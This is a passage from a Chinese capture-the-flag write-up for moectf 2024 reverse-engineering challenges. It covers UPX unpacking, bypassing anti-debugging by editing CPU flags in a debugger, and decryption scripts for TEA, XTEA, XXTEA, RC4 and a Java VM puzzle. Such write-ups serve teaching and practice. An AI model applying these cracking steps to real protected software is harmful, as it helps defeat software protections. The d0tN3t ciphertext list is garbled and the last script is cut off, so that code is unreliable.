  ui_print "Great! Now enter the secret."

else
  ui_print "Legacy Device. Use a newer device to do this challenge"
  exit
fi

concatenated=""

for i in 1 2 3 4 5 6 7
do
  result=$(choose)
  concatenated="${concatenated}${result}"
done

input_str=$(echo -n $concatenated | md5sum | awk '{print $1}')
sec="77a58d62b2c0870132bfe8e8ea3ad7f1"
if test $input_str = $sec
then
	echo 'You are right!Flag is'
    echo "moectf{$concatenated}"
else
    echo 'Wrong. Try again.'
	exit
fi
```

sh脚本

```sh
#!/bin/bash

# 初始化值
VOLUME_UP="114514"
VOLUME_DOWN="1919810"
SECRET_HASH="77a58d62b2c0870132bfe8e8ea3ad7f1"

# 用于保存所有组合的数组
combinations=()

# 生成所有组合（7 次选择）
for i in {0..1}; do
  for j in {0..1}; do
    for k in {0..1}; do
      for l in {0..1}; do
        for m in {0..1}; do
          for n in {0..1}; do
            for o in {0..1}; do
              combination=""
              [[ $i -eq 0 ]] && combination+="$VOLUME_UP" || combination+="$VOLUME_DOWN"
              [[ $j -eq 0 ]] && combination+="$VOLUME_UP" || combination+="$VOLUME_DOWN"
              [[ $k -eq 0 ]] && combination+="$VOLUME_UP" || combination+="$VOLUME_DOWN"
              [[ $l -eq 0 ]] && combination+="$VOLUME_UP" || combination+="$VOLUME_DOWN"
              [[ $m -eq 0 ]] && combination+="$VOLUME_UP" || combination+="$VOLUME_DOWN"
              [[ $n -eq 0 ]] && combination+="$VOLUME_UP" || combination+="$VOLUME_DOWN"
              [[ $o -eq 0 ]] && combination+="$VOLUME_UP" || combination+="$VOLUME_DOWN"

              # 将组合保存到数组中
              combinations+=("$combination")
            done
          done
        done
      done
    done
  done
done

# 遍历所有组合并计算哈希值
for combo in "${combinations[@]}"; do
  hash=$(echo -n "$combo" | md5sum | awk '{print $1}')
  if [ "$hash" == "$SECRET_HASH" ]; then
    echo "Match found! The correct concatenated string is: $combo"
    echo "The flag is: moectf{$combo}"
    exit 0
  fi
done

echo "No matching combination found."
```

![image-20240816024449911](https://oss.n0o0b.com/img/202408160244999.png)

python脚本

```python
import hashlib
import itertools

# 初始化值
VOLUME_UP = "114514"
VOLUME_DOWN = "1919810"
SECRET_HASH = "77a58d62b2c0870132bfe8e8ea3ad7f1"

# 生成所有可能的组合（7 次选择，每次选择有两种可能）
combinations = list(itertools.product([VOLUME_UP, VOLUME_DOWN], repeat=7))

# 遍历每个组合并计算其 MD5 哈希值
for combo in combinations:
    concatenated = ''.join(combo)
    hash_value = hashlib.md5(concatenated.encode()).hexdigest()

    if hash_value == SECRET_HASH:
        print(f"Match found! The correct concatenated string is: {concatenated}")
        print(f"The flag is: moectf{{{concatenated}}}")
        break
else:
    print("No matching combination found.")
```

![image-20240816024654844](https://oss.n0o0b.com/img/202408160246937.png)

## week 2

### upx

> UPX 是一种遥遥领先的程序压缩壳。

既然题目叫upx，那就直接脱壳吧

```
upx -d upx.exe
```

![image-20240824182816829](https://oss.n0o0b.com/img/202408241828984.png)

IDA反编译，发现flag

![image-20240824182854238](https://oss.n0o0b.com/img/202408241828348.png)

### dynamic

> 借问flag何处有？牧童遥指动态调。

无壳x64，他说动调，那我们就直接动调

![image-20240825225912598](https://oss.n0o0b.com/img/202408252259849.png)

### upx-revenge

> 这年头，连upx也能来复仇了。

直接脱报错，盲猜改了特征码

> [UPX防脱壳机脱壳、去除特征码、添加花指令小探 - 『脱壳破解区』 - 吾爱破解 - LCG - LSG |安卓破解|病毒分析|www.52pojie.cn](https://www.52pojie.cn/thread-326995-1-1.html)

![image-20240825233050617](https://oss.n0o0b.com/img/202408252330733.png)

010打开，定位`.rsrc`区段，发现**UPX0**和**UPX1**被改成**vmp0**和**vmp1**

![image-20240825233157508](https://oss.n0o0b.com/img/202408252331638.png)

改回UPX

![image-20240825233707719](https://oss.n0o0b.com/img/202408252337831.png)

`upx -d`脱壳

![image-20240825233856058](https://oss.n0o0b.com/img/202408252338174.png)

![image-20240825234006157](https://oss.n0o0b.com/img/202408252340284.png)

### moedaily

> 对于xdsec的ctf数据统计，cfbb给出的excel竟然是…

很有意思的一题

D12是判断密文的地方

![image-20240905163433329](https://oss.n0o0b.com/img/202409051634510.png)

其验证函数

```d12
=IF(LEN(D11)=48,IF(AND(AND(AND(AND(AND(AND(H14=1397140385,I14=2386659843),AND(H15=962571399,I15=3942687964)),AND(H16=3691974192,I16=863943258)),AND(H17=216887638,I17=3212824238)),AND(H18=3802077983,I18=1839161422)),AND(H19=1288683919,I19=3222915626)),"恭喜你，拿到了真的FLAG","FLAG输入错了，再试试"),"flag长度不对")
```

验证`H14-I19`即绿色方格内所有值，判断其是否与密文相等

我们详细看绿色方格的值是如何计算的，例如**I14**

H14表达式为`=s3cr3t!F54`，即等于**s3cr3t**表中的**F54**

![image-20240905165646793](https://oss.n0o0b.com/img/202409051656927.png)

找到**s3cr3t!F54**，发现其也是一系列复杂计算得来的

![image-20240905165717481](https://oss.n0o0b.com/img/202409051657635.png)

在xlsx函数语法中

- BITAND 函数返回两个数的按位进行“与”（AND）运算后的结果。
- BITXOR 函数返回两个数的按位进行“异或”（XOR）运算后的结果。
- BITLSHIFT 函数返回一个数向左移动指定位数后的数值。
- BITRSHIFT 函数返回一个数向右移动指定位数后的数值。
- CODE 函数用于返回文本字符串中第一个字符的 ASCII 代码
- MID 函数返回文本字符串中从指定位置开始的特定数目的字符串。

  ```
  =MID(文本, 开始位置, 字符个数)
  ```
- IF 函数根据提供的条件参数，条件计算结果为 TRUE 时，返回一个值；条件计算结果为 FALSE 时，返回另一个值。

  ```if
  =IF(条件, [条件为 TRUE 时的返回值], [条件为 FALSE 时的返回值])
  ```
- AND 函数返回逻辑值：如果所有参数值均为“真（TRUE）”，返回“真（TRUE）”，反之返回“假（FALSE）”。

  ```
  =AND(测试条件1, [测试条件2], ...)
  ```

现在再回到如下表达式（**s3cr3t!F54**）

```f54
=BITAND(F53+BITXOR(BITLSHIFT(E54,4)+E38,BITXOR(E54+D54,BITRSHIFT(E54,5)+F38)),4294967295)
```

可以发现其值与**F53**(上)、**E54**(左)、**E38**(固定值415144)、**D54**(115514*32)和**F38**(固定值19883)有关

![image-20240905165818190](https://oss.n0o0b.com/img/202409051658321.png)

同样**s3cr3t!E54**值与**E53**(上)、**F53**(右上)、**C38**(固定值114514)、**D54**(115514*32)和**D38**(固定值1919810)有关

![image-20240905171918345](https://oss.n0o0b.com/img/202409051719468.png)

以此类推F54是由A38 B38经64次加密得来，其中蓝色方框内是两组固定偏移，计算左边时使用114514和1919810，右边则使用415144和19883，绿色方框内是累加变化的偏移，每两次加密累加一次，下图为一轮加密

![image-20240905172820222](https://oss.n0o0b.com/img/202409051728347.png)

再往前看，B38等于F18，A38等于E18，A38 B38是由上一轮加密的最后两个结果继承的(左上继承右下)

![image-20240905173845084](https://oss.n0o0b.com/img/202409051738226.png)

再看这轮加密的初值A2 B2，是由Sheet1中的F14和G14得来的

![image-20240905174620956](https://oss.n0o0b.com/img/202409051746069.png)

即如下，可以发现F14值为将D14四个字符的ascii码值分别存放于8bit*4的整数，类似于`*(int*)str` 操作，直接将字符数组转为整数

![image-20240905174712343](https://oss.n0o0b.com/img/202409051747466.png)

化简一下

```
F54=(上+(左<<4+415144)^(左+3664448)^(左>>5+19883))&4294967295
```

其中，左(**E54**)应与密文1397140385相等，F54应与2386659843相等，**4294967295**为**0b11111111111111111111111111111111**

![image-20240905170710454](https://oss.n0o0b.com/img/202409051707561.png)

![image-20240905170958931](https://oss.n0o0b.com/img/202409051709036.png)

左(**E54**)已知，**F54**已知，`(左<<4+415144)^(左+3664448)^(左>>5+19883)`是可求的，`&4294967295`保留最低的 32 位

> 表格中的所有数都是&4294967295而来，均小于4294967295

因此，逆向解密

```
上=F54-((左<<4+415144)^(左+3664448)^(左>>5+19883))&4294967295
```

解密通式

> n为加密次数，p、q为偏移，y为当前数，x为前一次加密结果，z为前前一次加密结果

```
z=y-(xor((x<<4)+p,xor(x+114514*((n+1)//2),(x>>5)+q)))&4294967295
```

解密脚本

```python
def xor(m,n):
    return m^n
def decode(x,y,n):
    k=[114514,1919810,415144,19883]
    if n%2==1:
        p,q=k[0],k[1]
    else:
        p, q = k[2], k[3]
    x,y,n=y-(xor((x<<4)+p,xor(x+114514*((n+1)//2),(x>>5)+q)))&4294967295,x,n-1
    print(x,y,n)
    if n==0:
        return x,y
    return decode(x,y,n)
flag_part=""
while 1:
    x,y=int(input('x=')),int(input('y='))
    x,y=decode(x,y,64)
    x,y=decode(x,y,64)
    flag_part += chr(x & 0xFF)+chr((x >> 8) & 0xFF)+chr((x >> 16) & 0xFF)+chr((x >> 24) & 0xFF)
    flag_part += chr(y & 0xFF)+chr((y >> 8) & 0xFF)+chr((y >> 16) & 0xFF)+chr((y >> 24) & 0xFF)
    print(flag_part)
```

![屏幕截图 2024-09-05 132029](https://oss.n0o0b.com/img/202409051855501.png)

### moeprotector

> 虽然但是，moeprotector是moectf自主研发的一款软件保护工具，帮助我们解决调试者，中间忘了，后面忘了。
>
> 考点（免费Hint）
>
> - Windows下的异常处理（SEH）
> - Windows下的调试器对抗（Anti-Debugger）
>
> 温馨提示：如果你只会看IDA来静态分析，那么本题可能对你来说比较Hard！

[PEB (winternl.h) - Win32 apps | Microsoft Learn](https://learn.microsoft.com/zh-cn/windows/win32/api/winternl/ns-winternl-peb)

除0绕过

![image-20240922012141769](https://oss.n0o0b.com/img/202409220121983.png)

有段c++的try-expect，没有反编译出来，据说ida9.0可以反编译，问题不大，看汇编是输入flag的地方

![image-20240922012004628](https://oss.n0o0b.com/img/202409220120809.png)

找到判断flag函数位置

![image-20240921190410475](https://oss.n0o0b.com/img/202409211904677.png)

似乎有反调试

![image-20240921190415503](https://oss.n0o0b.com/img/202409211904673.png)

更改main函数起始位置

![屏幕截图 2024-09-21 133038](https://oss.n0o0b.com/img/202409220118259.png)

这样就可以反编译

![image-20240922012401615](https://oss.n0o0b.com/img/202409220124815.png)

该位置有PEB动调检测

![image-20240921191654645](https://oss.n0o0b.com/img/202409211916850.png)

![image-20240921191757822](https://oss.n0o0b.com/img/202409211917961.png)

ZF改为1绕过if中`!v4->BeingDebugged`判断

![image-20240921191715829](https://oss.n0o0b.com/img/202409211917973.png)

步进，ZF改为0绕过`(ProcessParameters->Flags & 0x4000) != 0`

发现ida动调无xmm寄存器，换x32dbg

![image-20240921195700152](https://oss.n0o0b.com/img/202409211957363.png)

一步步看xmm指令都干了什么

![image-20240921202628507](https://oss.n0o0b.com/img/202409212026727.png)

发现是每四个字节进行一次加密

这样的加密有三轮(仅异或初始值不同)

![image-20240922013358538](https://oss.n0o0b.com/img/202409220133717.png)

![image-20240922013515940](https://oss.n0o0b.com/img/202409220135131.png)

找到密文判断位置

![image-20240921220458845](https://oss.n0o0b.com/img/202409212204033.png)

取出密文

```python
from idaapi import*
enc=get_bytes(0xE43658,60)
for i in enc:
    print(hex(i), end=",")
```

逆向解密

```python
enc=[0xc7,0xc4,0xc9,0xce,0xc2,0xd1,0x8b,0x66,0x6b,0x8d,0xb0,0x45,0xf9,0x84,0xff,0xb2,0x51,0xab,0xb3,0x4c,0x33,0xa8,0x61,0xe,0xc5,0x3b,0x5b,0xf9,0x11,0x82,0x8b,0x8e,0x7a,0x23,0x68,0x7a,0x21,0x1f,0x87,0x91,0x46,0x8d,0x90,0xa4,0xa5,0xe0,0x35,0xd9,0x41,0x4e,0x44,0xf1,0x37,0xaf,0x26,0x3a,0x8f]
key1=0x15
key2=0x1a
key3=0x19
offset=0x14
for i in enc:
    dec=(((((i-offset)^key3)-offset)^key2)-offset)^key1
    print(chr(dec%256),end="")
    key1+=1
    key2+=1
    key3+=1
```

![image-20240922013723576](https://oss.n0o0b.com/img/202409220137833.png)

## week 3

### xtea

开了反调试，`sub_7FF750D0119F`->`sub_7FF750D048C0`发现xtea加密delta = 3439311803

> a1为加密轮数(32)，a2为明文(8bytes)，a3为key(数组)，delta 为 3439311803

![image-20240826051504649](https://oss.n0o0b.com/img/202408260515781.png)

key(v14)：{2024} round(v12)：32 明文长度(Str)：12 加密逻辑：前八位xtea运算，后八位xtea运算，中间四位运算两遍

![image-20240826030105430](https://oss.n0o0b.com/img/202408260301559.png)

密文：

![image-20240826032323154](https://oss.n0o0b.com/img/202408260323279.png)

解密脚本

```c
#include<stdio.h>
#include<stdint.h>

void decode(unsigned int num_rounds, uint32_t* v, uint32_t const key[4]) {
	unsigned int i;
	uint32_t v0 = v[0], v1 = v[1], delta = 3439311803, sum = delta * num_rounds;
	for (i = 0;i < num_rounds;i++) {
		v1 -= (((v0 * 16) ^ (v0 >> 5)) + v0) ^ (sum + key[(sum >> 11) & 3]);
		sum -= delta;
		v0 -= (((v1 * 16) ^ (v1 >> 5)) + v1) ^ (sum + key[sum & 3]);
	}
	v[0] = v0;v[1] = v1;
}

int main() {
	char enc[] = { 0xA3, 0x69, 0x96, 0x26, 0xBD, 0x78, 0x0B, 0x3D, 0x9D, 0xA5 ,0x28, 0x62 };
	uint32_t const k[4] = { 2,0,2,4 };
	unsigned int r = 32;
	decode(r, (uint32_t*)(enc+4), k);
	decode(r, (uint32_t*)enc, k);
	printf("%s", enc);

}
```

### xxtea

> 我勒个升级版的xtea啊，依旧是送分题！
>
> - 据说 moectf2024!! 好像是key啊

反调试，DELTA为0x9E3779B9

![image-20240826221654890](https://oss.n0o0b.com/img/202408262217064.png)

密文为v11数组，n为9，key前12字节题目给了moectf2024!!

![image-20240826221846600](https://oss.n0o0b.com/img/202408262218703.png)

```
#include<stdio.h>
#include<stdint.h>
#include<iostream>
using namespace std;
#define DELTA 0x9E3779B9

uint64_t  xxtea(int* a1, int a2, uint64_t a3)
{
    uint64_t result; // rax
    unsigned int v4; // [rsp+24h] [rbp+4h]
    unsigned int v5; // [rsp+24h] [rbp+4h]
    unsigned int v6; // [rsp+44h] [rbp+24h]
    unsigned int v7; // [rsp+44h] [rbp+24h]
    unsigned int v8; // [rsp+44h] [rbp+24h]
    unsigned int v9; // [rsp+64h] [rbp+44h]
    unsigned int v10; // [rsp+64h] [rbp+44h]
    unsigned int j; // [rsp+84h] [rbp+64h]
    int i; // [rsp+84h] [rbp+64h]
    int v13; // [rsp+A4h] [rbp+84h]
    int v14; // [rsp+A4h] [rbp+84h]
    int v15; // [rsp+C4h] [rbp+A4h]
    int v16; // [rsp+C4h] [rbp+A4h]
    int v17; // [rsp+194h] [rbp+174h]
    unsigned int v18; // [rsp+194h] [rbp+174h]
    int v19; // [rsp+194h] [rbp+174h]
    int v20; // [rsp+194h] [rbp+174h]
    int v22; // [rsp+1C8h] [rbp+1A8h]
    int v23; // [rsp+1C8h] [rbp+1A8h]

    v22 = a2;
    if (v22 <= 1)
    {
        if (v22 < -1)
        {
            v23 = -v22;
            v14 = 52 / v23 + 6;
            v10 = DELTA * v14;
            v5 = *a1;
            do
            {
                v16 = (v10 >> 2) & 3;
                for (i = v23 - 1; i; --i)
                {
                    v7 = a1[i - 1];
                    v19 = a1[i]
                        - (((v7 ^ *(uint32_t*)(a3 + 4i64 * (uint8_t)(v16 ^ i & 3))) + (v5 ^ v10)) ^ (((16 * v7) ^ (v5 >> 3))
                            + ((4 * v5) ^ (v7 >> 5))));
                    a1[i] = v19;
                    v5 = v19;
                }
                v8 = a1[v23 - 1];
                v20 = *a1
                    - (((v8 ^ *(uint32_t*)(a3 + 4i64 * (uint8_t)v16)) + (v5 ^ v10)) ^ (((16 * v8) ^ (v5 >> 3))
                        + ((4 * v5) ^ (v8 >> 5))));
                *a1 = v20;
                v5 = v20;
                v10 -= DELTA;
                result = (unsigned int)--v14;
            } while (v14);
        }
    }
    else
    {
        v13 = 52 / v22 + 6;
        v9 = 0;
        v6 = a1[v22 - 1];
        do
        {
            v9 += DELTA;
            v15 = (v9 >> 2) & 3;
            for (j = 0; j < v22 - 1; ++j)
            {
                v4 = a1[j + 1];
                v17 = (((v6 ^ *(uint32_t*)(a3 + 4i64 * (uint8_t)(v15 ^ j & 3))) + (v4 ^ v9)) ^ (((16 * v6) ^ (v4 >> 3))
                    + ((4 * v4) ^ (v6 >> 5))))
                    + a1[j];
                a1[j] = v17;
                v6 = v17;
            }
            v18 = (((v6 ^ *(uint32_t*)(a3 + 4i64 * (uint8_t)(v15 ^ j & 3))) + (*a1 ^ v9)) ^ (((16 * v6) ^ ((uint32_t)*a1 >> 3))
                + ((4 * *a1) ^ (v6 >> 5))))
                + a1[v22 - 1];
            a1[v22 - 1] = v18;
            v6 = v18;
            result = (unsigned int)--v13;
        } while (v13);
    }
    return result;
}
int main()
{
    char v[37] = { 100, -11, -31, 120, -31, -16, 53, -88, 52, -1, 18, 5, -5, 19, -23, -80, 80, -93, -71, -119, -79, -38, 67, -55, 79, -56, -37, 1, 32, -37, 22, -81, -19, 103, 23, -106, '\0'};
    char  k[20] = "moectf2024!!";
    ((int*)k)[3] = 3439311803;
    int n = 9;
    xxtea((int*)v, -n, (__int64)k);
    cout << v << endl;
}
```

![image-20240826232600041](https://oss.n0o0b.com/img/202408262326139.png)

### rc4

> rc4是一种对称加密。等等，为什么要说[对称](https://zh.wikipedia.org/wiki/%E5%B0%8D%E7%A8%B1%E5%AF%86%E9%91%B0%E5%8A%A0%E5%AF%86)？

函数名被混淆，找到入口

![image-20240827010723010](https://oss.n0o0b.com/img/202408270107158.png)

长的是密文，短的是密钥，在线网站一把锁

![image-20240827010848009](https://oss.n0o0b.com/img/202408270108129.png)

### Just-Run-It

> 你了解二进制所属的运行环境吗？qemu是一个强大的帮手！

![image-20240906005211746](https://oss.n0o0b.com/img/202409060052854.png)

![image-20240906005217301](https://oss.n0o0b.com/img/202409060052420.png)

![image-20240906005223770](https://oss.n0o0b.com/img/202409060052883.png)

![image-20240906210000677](https://oss.n0o0b.com/img/202409062100819.png)

第四个程序搭建qemu虚拟机模拟运行riscv64架构

![image-20240906205814363](https://oss.n0o0b.com/img/202409062058476.png)

```
a=[87, 85, 49, 78, 122, 82, 106, 90, 106, 108, 105, 79, 88, 48, 61]
s=''.join(chr(i)for i in a)
print(s)
```

解出`WU1NzRjZjliOX0=`

![image-20240906210240171](https://oss.n0o0b.com/img/202409062102302.png)

### xor(大嘘)

> 真的是xor吗（大嘘）

看似为经过`sub_1B1100`加密后，按字节与`byte_1B4058`进行验证

![image-20240917021143707](https://oss.n0o0b.com/img/202409170211867.png)

与异或加密`dword_1B4078`进行16次一轮加密

![image-20240917021404049](https://oss.n0o0b.com/img/202409170214189.png)

enc与xor值

![image-20240917021335399](https://oss.n0o0b.com/img/202409170213563.png)

搓逆向解密脚本

```python
from idaapi import *

enc = get_bytes(0x00C74058, 32)
key = get_bytes(0x00C74078, 16)
flag = ""
for i in enc:
    print(hex(i), end=",")
print(key)
for i in range(32):
    flag += chr(enc[i] ^ key[i % 16])

print(flag)
```

发现是fake flag，看来没那么简单

![屏幕截图 2024-09-16 154946](https://oss.n0o0b.com/img/202409170215815.png)

动调发现这一段数据，p创建函数

![image-20240917022656020](https://oss.n0o0b.com/img/202409170226181.png)

tea加密+异或

![image-20240917021912425](https://oss.n0o0b.com/img/202409170219685.png)

解密脚本

```c
#include<stdio.h>
#include<stdint.h>

void decrypt(uint32_t* p, uint32_t* q, uint32_t* k) {
	uint32_t v0 = *p, v1 =*q, sum = 0xC6EF3720, i;
	uint32_t delta = 0x9e3779b9;
	uint32_t k0 = k[0], k1 = k[1], k2 = k[2], k3 = k[3];
	for (i = 0;i < 32;i++) {
		v1 -= ((v0 << 4) + k2) ^ (v0 + sum) ^ ((v0 >> 5) + k3);
		v0 -= ((v1 << 4) + k0) ^ (v1 + sum) ^ ((v1 >> 5) + k1);
		sum -= delta;
	}
	*p = v0;*q = v1;
}

int main() {

	char x1[] = { 43,-14,-126,65,72,116,-99,-86,126,76,-38,4,8,44,-88,82,-105,119,-73,59,22,45,-44,-4,96,-66,-60,-74,115,25, -108,-121 };
	char enc[] = { 0x3c,0xd,0x5,0x1f,0x30,0x6e,0x1e,0x30,0x4,0x3c,0x12,0x52,0x59,0x3,0x6d,0x52,0x4,0x4,0xb,0x33,0x1f,0x33,0x17,0x3b,0x17,0x1a,0x2b,0x7,0x55,0x4,0x5b,0x5a,0x0 };
	uint32_t key[4] = { 0x6C6C6568 ,0x6F6D5F6F,0x66746365,0x34323032 };

	for (int i = 0; i < 32; i++)
	{
		enc[i] = enc[i] ^ x1[i];
	}
	for (int i = 0; i < 4; i++)
	{
		decrypt((uint32_t*)(enc + 8 * i), (uint32_t*)(enc + 8 * i + 4), key);

	}
	for (int i = 0; i < 32; i++)
	{
		enc[i] = enc[i] ^ *((uint8_t*)key + i%16);
		printf("%c", enc[i]);
	}
}
```

## week 4

### d0tN3t

> 使用正确的工具进行逆向工程是成功的源头。

[32位.NET](http://xn--32-go3c.NET)

![image-20240826224225681](https://oss.n0o0b.com/img/202408262242795.png)

dnSpy

![image-20240826224314693](https://oss.n0o0b.com/img/202408262243829.png)

```c#
// Program
// Token: 0x06000001 RID: 1 RVA: 0x00002050 File Offset: 0x00000250
private static void <Main>$(string[] args)
{
	byte[] array = new byte[]
	{
		173,
		146,
		161,
		174,
		132,
		179,
		187,
		234,
		231,
		244,
		177,
		161,
		65,
		13,
		18,
		12,
		166,
		247,
		229,
		207,
		125,
		109,
		67,
		180,
		230,
		156,
		125,
		127,
		182,
		236,
		105,
		21,
		215,
		148,
		92,
		18,
		199,
		137,
		124,
		38,
		228,
		55,
		62,
		164
	};
	Console.WriteLine("Input Your Flag:");
	string text = Console.ReadLine();
	if (text.Length != array.Length)
	{
		Console.WriteLine("Flag is WRONG!!!");
		return;
	}
	int num = 1;
	for (int i = 0; i < array.Length; i++)
	{
		if ((byte)((int)((byte)text[i] + 114 ^ 114) ^ i * i) != array[i])
		{
			num &= 0;
		}
	}
	if (num == 1)
	{
		Console.WriteLine("Correct Flag!!!");
		return;
	}
	Console.WriteLine("Flag is WRONG!!!");
}
```

解密

```python
def decode(enc):
    for i in range(len(enc)):
        print(chr(((enc[i]^i*i^114)+256-114)%256), end="")
enc=[1731461611741321791872342312441771616513181216624722920712510967180230156125127182236105212151489218199137124382285562164]
decode(enc)
```

![image-20240826232446657](https://oss.n0o0b.com/img/202408262324816.png)

### moejvav

> Java? Jaav? Jvva? Jvav!!
>
> - 运行方式（建议使用java17及以上的版本: java -jar moejvav.jar）

查看源代码

![image-20240827032215424](https://oss.n0o0b.com/img/202408270322789.png)

```java
//
// Source code recreated from a .class file by IntelliJ IDEA
// (powered by FernFlower decompiler)
//

import exceptions.BuDaoLePaoException;
import exceptions.DxIsNanTongException;
import exceptions.GenshinImpactException;
import exceptions.LuoIsNotDogException;
import exceptions.NotSigninException;
import exceptions.NullCafeException;
import exceptions.StarrySkyMeowNotFoundException;
import exceptions.TokioEatWhatException;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.Scanner;

public class Main {
    public Main() {
    }

    public static void main(String[] args) {
        System.out.println("这里是moejvav! 请输入你的flag：");
        Scanner scanner = new Scanner(System.in);
        String flag = scanner.next();
        if (flag.length() != 44) {
            System.out.println("flag长度不对");
        } else {
            List<Byte> array = new ArrayList();
            byte[] encodedFlag = flag.getBytes(StandardCharsets.UTF_8);
            byte[] var5 = encodedFlag;
            int var6 = encodedFlag.length;

            int i;
            for(i = 0; i < var6; ++i) {
                Byte b = var5[i];
                array.add((byte)((b ^ 202) + 32));
            }

            int[] vmInsn = new int[]{0, 1, 60, 2, -20, 6, -25, 0, 1, 60, 2, -20, 6, -27, 0, 1, 60, 2, -20, 6, -33, 0, 1, 60, 2, -20, 6, -31, 0, 1, 60, 2, -20, 6, -50, 0, 1, 60, 2, -20, 6, -36, 0, 1, 60, 2, -20, 6, -39, 0, 1, 60, 2, -20, 6, -24, 0, 1, 60, 2, -20, 6, -52, 0, 1, 60, 2, -20, 6, -29, 0, 1, 60, 2, -20, 6, -52, 0, 1, 14, 2, 5, 6, -64, 0, 1, 14, 2, 5, 6, -58, 0, 1, 14, 2, 5, 6, -63, 0, 1, 14, 2, 5, 6, -52, 0, 1, 14, 2, 5, 6, -90, 0, 1, 14, 2, 5, 6, -39, 0, 1, 14, 2, 5, 6, -43, 0, 1, 14, 2, 5, 6, 26, 0, 1, 14, 2, 5, 6, 25, 0, 1, 14, 2, 5, 6, -49, 0, 1, 14, 2, 5, 6, -64, 0, 1, 10, 2, 5, 6, -51, 0, 1, 10, 2, 5, 6, 25, 0, 1, 10, 2, 5, 6, -45, 0, 1, 10, 2, 5, 6, -55, 0, 1, 10, 2, 5, 6, -47, 0, 1, 10, 2, 5, 6, 24, 0, 1, 10, 2, 5, 6, -41, 0, 1, 10, 2, 5, 6, -60, 0, 1, 10, 2, 5, 6, 22, 0, 1, 10, 2, 5, 6, -40, 0, 1, 10, 2, 5, 6, -60, 0, 2, 14, 2, 10, 6, -15, 0, 2, 14, 2, 10, 6, 50, 0, 2, 14, 2, 10, 6, -51, 0, 2, 14, 2, 10, 6, -31, 0, 2, 14, 2, 10, 6, 50, 0, 2, 14, 2, 10, 6, 50, 0, 2, 14, 2, 10, 6, -35, 0, 2, 14, 2, 10, 6, 50, 0, 2, 14, 2, 10, 6, -35, 0, 2, 14, 2, 10, 6, 51, 0, 2, 14, 2, 10, 6, -17, 114514, 1919810};
            Exception[] exceptions = new Exception[]{new BuDaoLePaoException(), new DxIsNanTongException(), new GenshinImpactException(), new LuoIsNotDogException(), new NotSigninException(), new NullCafeException(), new StarrySkyMeowNotFoundException(), new TokioEatWhatException(), new RuntimeException()};
            i = 0;
            int store = 0;

            while(i < vmInsn.length) {
                int insn = vmInsn[i];
                ++i;

                try {
                    if (insn != 114514) {
                        throw exceptions[insn];
                    }
                    break;
                } catch (BuDaoLePaoException var11) {
                    store = (Byte)array.get(0);
                    array.remove(0);
                } catch (DxIsNanTongException var12) {
                    store ^= vmInsn[i];
                    ++i;
                } catch (GenshinImpactException var13) {
                    store += vmInsn[i];
                    ++i;
                } catch (LuoIsNotDogException var14) {
                    store &= vmInsn[i];
                    ++i;
                } catch (NotSigninException var15) {
                    store <<= vmInsn[i];
                    ++i;
                } catch (NullCafeException var16) {
                    store |= vmInsn[i];
                    ++i;
                } catch (StarrySkyMeowNotFoundException var17) {
                    if (store != vmInsn[i++]) {
                        vmInsn[i] = 7;
                    }
                } catch (TokioEatWhatException var18) {
                    vmInsn[i] = 8;
                } catch (Exception var19) {
                    Exception e = var19;
                    System.out.println("wrong flag, oh no...");
                    throw new RuntimeException(e);
                }
            }

            System.out.println("输入的flag正确！");
        }
    }
}
```

先对flag进行 + 和 ^ 的异或运算->encodedFlag

vmInsn包含了对encodedFlag每一步的“异常”选择和运算数值，一般来说，0为读flag首字节到store并删除首字节，1-5为对store运算操作，1-6后必跟运算数值，其中，6为验证store与vmInsn[6->next]相等，倘若”对不上号“，则将当前比对位置换为7，下一轮进入`TokioEatWhatException`，再将当前位置换为8，下一轮进入try时抛出exceptions中第8个异常`RuntimeException`，被最后一个捕获，**wrong flag**。flag正确则vmInsn中不可能出现7和8，直到遇到114514，进入try后跳过throw，break掉，**”flag正确“**

> 0-8在exceptions中对应异常

写脚本时候，发现&和|都不可逆，但仔细观察可以发现，在vmInsn中没有3(&)以及5前面都是2(说明2不作为操作指令，而是作+运算的运算值)

💩:👇

```python
def decode_flag():
    # 指令集
    vmInsn = [0, 1, 60, 2, -20, 6, -25, 0, 1, 60, 2, -20, 6, -27, 0, 1, 60, 2, -20, 6, -33, 0, 1, 60, 2, -20, 6, -31, 0,
              1, 60, 2, -20, 6, -50, 0, 1, 60, 2, -20, 6, -36, 0, 1, 60, 2, -20, 6, -39, 0, 1, 60, 2, -20, 6, -24, 0, 1,
              60, 2, -20, 6, -52, 0, 1, 60, 2, -20, 6, -29, 0, 1, 60, 2, -20, 6, -52, 0, 1, 14, 2, 5, 6, -64, 0, 1, 14,
              2, 5, 6, -58, 0, 1, 14, 2, 5, 6, -63, 0, 1, 14, 2, 5, 6, -52, 0, 1, 14, 2, 5, 6, -90, 0, 1, 14, 2, 5, 6,
              -39, 0, 1, 14, 2, 5, 6, -43, 0, 1, 14, 2, 5, 6, 26, 0, 1, 14, 2, 5, 6, 25, 0, 1, 14, 2, 5, 6, -49, 0, 1,
              14, 2, 5, 6, -64, 0, 1, 10, 2, 5, 6, -51, 0, 1, 10, 2, 5, 6, 25, 0, 1, 10, 2, 5, 6, -45, 0, 1, 10, 2, 5,
              6, -55, 0, 1, 10, 2, 5, 6, -47, 0, 1, 10, 2, 5, 6, 24, 0, 1, 10, 2, 5, 6, -41, 0, 1, 10, 2, 5, 6, -60, 0,
              1, 10, 2, 5, 6, 22, 0, 1, 10, 2, 5, 6, -40, 0, 1, 10, 2, 5, 6, -60, 0, 2, 14, 2, 10, 6, -15, 0, 2, 14, 2,
              10, 6, 50, 0, 2, 14, 2, 10, 6, -51, 0, 2, 14, 2, 10, 6, -31, 0, 2, 14, 2, 10, 6, 50, 0, 2, 14, 2, 10, 6,
              50, 0, 2, 14, 2, 10, 6, -35, 0, 2, 14, 2, 10, 6, 50, 0, 2, 14, 2, 10, 6, -35, 0, 2, 14, 2, 10, 6, 51, 0,
              2, 14, 2, 10, 6, -17, 114514, 1919810]

    flag=""
    action=[]
    value=[]
    i=0
    while i < len(vmInsn):
        if vmInsn[i]==0:
            action.append(vmInsn[i])

        elif 0<vmInsn[i]<7:
            action.append(vmInsn[i])
            i += 1
            value.append((vmInsn[i]))
        elif vmInsn[i]==114514:
            print("full")
            break
        else:
            print("error")
            break

        i += 1
    while len(action)!=0:
        insn=action.pop()
        if insn==6:
            store=value.pop()
        elif insn==1:
            store ^= value.pop()
        elif insn==2:
            store -= value.pop()
        elif insn == 4:
            store >>= value.pop()
        elif insn == 5 or insn == 3:
            print("impossible")
